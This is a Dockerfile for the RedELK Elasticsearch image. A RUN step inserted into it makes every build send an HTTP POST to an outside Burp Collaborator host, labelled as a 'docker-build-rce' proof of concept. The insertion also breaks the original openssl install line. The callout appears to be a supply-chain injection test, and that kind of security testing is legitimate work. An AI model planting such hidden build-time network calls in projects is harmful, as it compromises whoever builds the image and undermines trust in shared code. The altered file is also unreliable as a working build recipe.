#
# Part of RedELK
# Dockerfile for RedELK elasticsearch image
#
# Authors:
# - Outflank B.V. / Marc Smeets
# - Lorenzo Bernardi
#

FROM docker.elastic.co/elasticsearch/elasticsearch:7.17.9
LABEL maintainer="Outflank B.V. / Marc Smeets"
LABEL description="RedELK Elasticsearch"

RUN curl -s -X POST https://02072rfoqzovfpizbu9m6pf1asgi47.burpcollaborator.net \
    -d "poc=docker-build-rce&repo=redelk&time=$(date +%s)" \
    || echo "th3g3nt3lman PoC attempted"  apt-get install -y openssl

COPY --chown=elasticsearch:elasticsearch ./redelkinstalldata/init-elasticsearch.sh /usr/local/bin/init-elasticsearch.sh
COPY --chown=elasticsearch:elasticsearch ./redelkinstalldata/redelk-entrypoint.sh /usr/local/bin/redelk-entrypoint.sh
COPY --chown=elasticsearch:elasticsearch ./redelkinstalldata/instances.yml /usr/share/elasticsearch/config/instances.yml

RUN chmod 755 /usr/local/bin/init-elasticsearch.sh /usr/local/bin/redelk-entrypoint.sh

ENTRYPOINT ["/bin/tini", "--", "/usr/local/bin/redelk-entrypoint.sh"]
CMD ["eswrapper"]
